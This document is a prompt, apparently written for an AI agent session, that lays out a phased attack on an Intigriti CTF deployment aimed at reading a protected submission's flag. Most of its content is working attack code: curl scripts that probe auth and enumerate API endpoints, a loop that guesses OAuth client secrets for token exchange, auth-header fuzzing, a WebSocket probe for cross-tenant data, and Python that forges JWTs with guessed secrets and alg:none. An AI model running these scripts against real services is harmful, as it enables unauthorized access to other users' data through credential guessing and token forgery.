# Pass 41 — Token-Mint Hunt + Agents Backend Breach

Copy this entire prompt into the VM Claude session. Self-contained.

---

## CONTEXT

Authorized CTF on `app.pwn.intigriti.rocks`. Goal: read `pocDescription`
from `FLAGPROJECT-MSH5B19R`. We have RESEARCHER role.

**Pass 40 proved:**
- `/bff/*` management endpoints DO NOT EXIST on this deployment (Stencil catch-all)
- CSRF header is `X-CSRF-TOKEN` (dashed), not `X-CSRF: 1`
- No company SPA exists — only `/researcher/` is deployed
- `/api/agents/` is a **separate Nest.js backend** (health=200, sessions=401 JSON)
- SPA has ZERO `/api/agents/` references — this is backend-to-backend triage infra
- Architecture: "Agents API uses Signed tenant-scoped session token" + receives
  "Decrypted submission data of a single submission"
- New unexplored backends: `/api/communication`, `/api/crowd-recon`, `/api/invoice`
- New WebSocket: `/ws/core/researcher`

**Account**: ogunlanadayo01187@gmail.com (creds on disk)

**Rules**: `X-Intigriti-Username: treyky` on every request, 2.5s pacing.
Flag string → `/tmp/flag.txt` ONLY. All other results → `vm-results/41-token-mint-results.md`.

---

## THE THESIS

The `/api/agents/` backend exists to let the triage agent read decrypted
submission data. It authenticates via a "signed tenant-scoped session token"
— NOT a standard OIDC access token. Something mints that token. If we can
trigger that mint with controllable parameters, we can forge access to any
submission including FLAGPROJECT-MSH5B19R.

---

## PHASE 1: Determine Whether BFF Attaches Tokens to Agent Routes

The YARP proxy has per-route TokenType. We need to know if `/api/agents/*`
gets our access token attached, or if it expects something we supply ourselves.

Use the existing session cookies from `/home/ubuntu/intigriti-pwn-creds/`.

```bash
#!/bin/bash
COOKIE=$(cat /home/ubuntu/intigriti-pwn-creds/main.cookies)
CSRF=$(cat /home/ubuntu/intigriti-pwn-creds/main.csrf)
BASE="https://app.pwn.intigriti.rocks"
HDR="X-Intigriti-Username: treyky"

echo "=== WITH session cookie ==="
curl -sS -D- -o /tmp/agents-auth.txt \
  -H "$HDR" \
  -H "X-CSRF-TOKEN: $CSRF" \
  -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
  "$BASE/api/agents/sessions" 2>&1 | head -30
echo "BODY:"; cat /tmp/agents-auth.txt
sleep 3

echo -e "\n=== WITHOUT session cookie ==="
curl -sS -D- -o /tmp/agents-noauth.txt \
  -H "$HDR" \
  "$BASE/api/agents/sessions" 2>&1 | head -30
echo "BODY:"; cat /tmp/agents-noauth.txt
sleep 3

echo -e "\n=== POST with cookie ==="
curl -sS -D- -o /tmp/agents-post.txt -X POST \
  -H "$HDR" \
  -H "X-CSRF-TOKEN: $CSRF" \
  -H "Content-Type: application/json" \
  -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
  -d '{}' \
  "$BASE/api/agents/sessions" 2>&1 | head -30
echo "BODY:"; cat /tmp/agents-post.txt
sleep 3

echo -e "\n=== POST without cookie ==="
curl -sS -D- -o /tmp/agents-post-noauth.txt -X POST \
  -H "$HDR" \
  -H "Content-Type: application/json" \
  -d '{}' \
  "$BASE/api/agents/sessions" 2>&1 | head -30
echo "BODY:"; cat /tmp/agents-post-noauth.txt
```

**Decision point**:
- If WITH-cookie and WITHOUT-cookie responses DIFFER → BFF attaches a token,
  agents backend rejects it (wrong scope). Go to Phase 2.
- If IDENTICAL → BFF doesn't attach anything (`TokenType=None` or the route
  expects a custom auth header). Go to Phase 3.
- If POST WITH-cookie returns 200/201/4xx-different → session creation works
  or needs specific body. Go to Phase 4 immediately.

---

## PHASE 2: Token Exchange via IdP

If BFF attaches tokens but agents rejects them, the token has wrong
scope/audience. The IdP supports token-exchange grant.

```bash
# Step 2A: Get IdP endpoints
curl -sS -H "$HDR" \
  "https://login.pwn.intigriti.rocks/.well-known/openid-configuration" \
  | python3 -m json.tool > /tmp/oidc-config.json
cat /tmp/oidc-config.json
sleep 3

# Note the token_endpoint and any token-exchange related fields.
# Also check for custom endpoints:
TOKEN_EP=$(python3 -c "import json; d=json.load(open('/tmp/oidc-config.json')); print(d.get('token_endpoint',''))")
echo "Token endpoint: $TOKEN_EP"
```

```bash
# Step 2B: Try token exchange at IdP (needs client_secret — won't work directly,
# but try anyway; the sandbox might have relaxed validation)
# 
# RFC 8693 token exchange:
# - grant_type=urn:ietf:params:oauth:grant-type:token-exchange
# - subject_token = our researcher access token (from localStorage or cookie)
# - subject_token_type = urn:ietf:params:oauth:token-type:access_token
# - requested_token_type = urn:ietf:params:oauth:token-type:access_token
# - audience = api/agents (or whatever the agents backend expects)
# - scope = agents:read OR triage OR company

# We don't have client_secret, but try without it and with common test values:
for SECRET in "" "secret" "bff-init" "BFF-INIT" "Password1!" "test"; do
  echo -e "\n--- client_secret='$SECRET' ---"
  curl -sS -X POST "$TOKEN_EP" \
    -H "$HDR" \
    -d "grant_type=urn:ietf:params:oauth:grant-type:token-exchange" \
    -d "client_id=bff-init" \
    --data-urlencode "client_secret=$SECRET" \
    -d "subject_token=researcher_placeholder" \
    -d "subject_token_type=urn:ietf:params:oauth:token-type:access_token" \
    -d "audience=api/agents" \
    -d "scope=openid triage" \
    2>&1 | head -20
  sleep 2.5
done
```

**For the subject_token**: if localStorage has a researcher token, extract it
from the Playwright context. If not, the session cookie's encrypted value
won't work as a bearer — we need the actual access_token that the BFF stores
in its session.

---

## PHASE 3: Custom Auth Header Discovery

If the BFF doesn't attach tokens to agent routes, the agents backend
expects auth through a header we supply. Probe:

```bash
# Generate a plausible tenant-scoped token structure
# "Signed tenant-scoped session token" suggests it's a JWT signed with
# a shared secret between BFF and agents backend

TARGET="FLAGPROJECT-MSH5B19R"

# Try various auth header formats
HEADERS=(
  "Authorization: Bearer test"
  "X-Agent-Token: test"
  "X-Session-Token: test"
  "X-Tenant-Token: test"
  "X-Intigriti-AgentToken: test"
  "X-Intigriti-SessionToken: test"
  "X-Intigriti-LocalAccessToken: Bearer test"
)

for H in "${HEADERS[@]}"; do
  echo -e "\n--- $H ---"
  curl -sS -D- \
    -H "$HDR" \
    -H "$H" \
    "$BASE/api/agents/sessions" 2>&1 | head -15
  sleep 2.5
done
```

```bash
# If any header produces a DIFFERENT error (400 "invalid token" vs 401 "missing"),
# that's the right header. Then:

# Try with the researcher localStorage token
# (get it from Playwright: page.evaluate("localStorage.getItem('researcher_token')"))

# Try with the session cookie value itself
echo -e "\n--- Cookie value as bearer ---"
curl -sS -D- \
  -H "$HDR" \
  -H "Authorization: Bearer $COOKIE" \
  "$BASE/api/agents/sessions" 2>&1 | head -15
sleep 2.5
```

---

## PHASE 4: Enumerate the Agents API Surface

Regardless of auth, map the full surface. Error messages reveal structure.

```bash
PATHS=(
  "/api/agents"
  "/api/agents/"
  "/api/agents/health"
  "/api/agents/sessions"
  "/api/agents/sessions/"
  "/api/agents/docs"
  "/api/agents/swagger"
  "/api/agents/swagger-ui"
  "/api/agents/api-docs"
  "/api/agents/openapi.json"
  "/api/agents/openapi.yaml"
  "/api/agents/.well-known/openapi"
  "/api/agents/graphql"
  "/api/agents/submissions"
  "/api/agents/submissions/$TARGET"
  "/api/agents/submissions/$TARGET/content"
  "/api/agents/submissions/$TARGET/decrypt"
  "/api/agents/chat"
  "/api/agents/chat/sessions"
  "/api/agents/completions"
  "/api/agents/analyze"
  "/api/agents/triage"
  "/api/agents/triage/$TARGET"
  "/api/agents/token"
  "/api/agents/auth"
  "/api/agents/auth/token"
  "/api/agents/sessions/create"
)

echo "=== Agents API surface enumeration ==="
for P in "${PATHS[@]}"; do
  P_EXPANDED="${P//\$TARGET/$TARGET}"
  RESP=$(curl -sS -D- -o /tmp/agent-enum.txt \
    -H "$HDR" \
    -H "X-CSRF-TOKEN: $CSRF" \
    -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
    "$BASE$P_EXPANDED" 2>&1)
  STATUS=$(echo "$RESP" | head -1)
  BODY=$(cat /tmp/agent-enum.txt)
  
  # Skip if it's the Stencil catch-all (235KB HTML)
  BODYLEN=${#BODY}
  if [ "$BODYLEN" -gt 100000 ]; then
    echo "[CATCH-ALL] $P_EXPANDED"
  else
    echo "[$STATUS] $P_EXPANDED"
    echo "  Body: ${BODY:0:300}"
  fi
  sleep 2.5
done
```

**KEY**: If `/api/agents/swagger` or `/api/agents/openapi.json` returns anything,
that's the complete API documentation. Nest.js commonly exposes Swagger/OpenAPI.
**This is the highest-value single probe in this phase.**

---

## PHASE 5: Enumerate New Backends

Three unexplored backends from env.json. Same pattern: health/docs check first.

```bash
BACKENDS=("/api/communication" "/api/crowd-recon" "/api/invoice")

for BE in "${BACKENDS[@]}"; do
  echo -e "\n=== $BE ==="
  for SUFFIX in "" "/" "/health" "/swagger" "/openapi.json" "/api-docs" \
                "/docs" "/graphql" "/submissions" "/submissions/$TARGET"; do
    URL="$BASE${BE}${SUFFIX}"
    URL="${URL//\$TARGET/$TARGET}"
    RESP=$(curl -sS -w "\n%{http_code}" \
      -H "$HDR" \
      -H "X-CSRF-TOKEN: $CSRF" \
      -H "Cookie: __Host-Intigriti.Web.Researcher=$COOKIE; __Host-Intigriti.CsrfToken.Researcher=$CSRF" \
      "$URL" 2>&1)
    CODE=$(echo "$RESP" | tail -1)
    BODY=$(echo "$RESP" | head -c 500)
    
    if [ ${#BODY} -lt 100000 ] && [ "$CODE" != "404" ]; then
      echo "  [$CODE] ${BE}${SUFFIX}: ${BODY:0:200}"
    fi
    sleep 2.5
  done
done
```

---

## PHASE 6: WebSocket `/ws/core/researcher`

Different from the known SignalR hub at `/api/user/events`. Could be a raw
WebSocket that broadcasts cross-tenant events.

```python
# Use Python websockets library
import asyncio, websockets, json, ssl, os

async def probe_ws():
    COOKIE = open("/home/ubuntu/intigriti-pwn-creds/main.cookies").read().strip()
    CSRF = open("/home/ubuntu/intigriti-pwn-creds/main.csrf").read().strip()
    
    headers = {
        "Cookie": f"__Host-Intigriti.Web.Researcher={COOKIE}; __Host-Intigriti.CsrfToken.Researcher={CSRF}",
        "X-Intigriti-Username": "treyky",
        "X-CSRF-TOKEN": CSRF,
    }
    
    url = "wss://app.pwn.intigriti.rocks/ws/core/researcher"
    
    ssl_ctx = ssl.create_default_context()
    
    try:
        async with websockets.connect(url, extra_headers=headers,
                                       ssl=ssl_ctx, open_timeout=15) as ws:
            print(f"Connected to {url}")
            
            # Listen for 30 seconds
            try:
                async for msg in asyncio.wait_for(ws.recv(), timeout=30):
                    print(f"Received: {msg[:500]}")
            except asyncio.TimeoutError:
                print("No messages in 30s")
            
            # Try sending queries
            queries = [
                {"type": "subscribe", "channel": "submissions"},
                {"action": "getSubmission", "id": "FLAGPROJECT-MSH5B19R"},
                json.dumps({"protocol": "json", "version": 1}) + "\x1e",
            ]
            for q in queries:
                payload = q if isinstance(q, str) else json.dumps(q)
                await ws.send(payload)
                print(f"Sent: {payload[:200]}")
                try:
                    resp = await asyncio.wait_for(ws.recv(), timeout=10)
                    print(f"Response: {resp[:500]}")
                except asyncio.TimeoutError:
                    print("No response")
                await asyncio.sleep(2.5)
                
    except Exception as e:
        print(f"WS error: {e}")

asyncio.run(probe_ws())
```

---

## PHASE 7: Agents Token Forgery (if Phases 1-4 reveal the token format)

If ANY phase reveals what the tenant-scoped token looks like (from Swagger docs,
error messages, or a successful exchange), forge one:

```python
import jwt, json, time

now = int(time.time())
TARGET = "FLAGPROJECT-MSH5B19R"

# Common signing secrets for dev/sandbox environments
SECRETS = ["", "secret", "test", "development", "pwn", "intigriti",
           "agents-secret", "agent-token-secret", "tenant-secret"]

for secret in SECRETS:
    for alg in ["HS256", "none"]:
        payload = {
            "sub": "triage-agent",
            "tenant": "intigriti",
            "scope": "submissions:read",
            "submission_id": TARGET,
            "role": "TRIAGE",
            "iss": "https://app.pwn.intigriti.rocks",
            "aud": "agents-api",
            "iat": now,
            "exp": now + 3600,
        }
        
        if alg == "none":
            token = jwt.encode(payload, "", algorithm="HS256")
            # Manually construct alg:none
            import base64
            h = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
            p = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
            token = f"{h}.{p}."
        else:
            token = jwt.encode(payload, secret, algorithm=alg)
        
        # Try it
        # curl with this token against /api/agents/sessions
        print(f"alg={alg} secret='{secret}' → {token[:60]}...")
```

Adapt the JWT claims based on whatever Swagger/error messages reveal about
expected fields (tenant ID format, issuer, audience, required scopes).

---

## RECORDING

Write ALL results to `vm-results/41-token-mint-results.md` with sections per phase.

**Decision tree**:
- Swagger/OpenAPI found → READ IT ALL, it's the map to the flag
- Token exchange works → mint a triage-scoped token → call agents API
- Custom header found → try every token format
- New backend has submissions endpoint → try it directly
- WebSocket leaks data → capture and report

**If you find the flag**: `/tmp/flag.txt` ONLY. Not in results file.
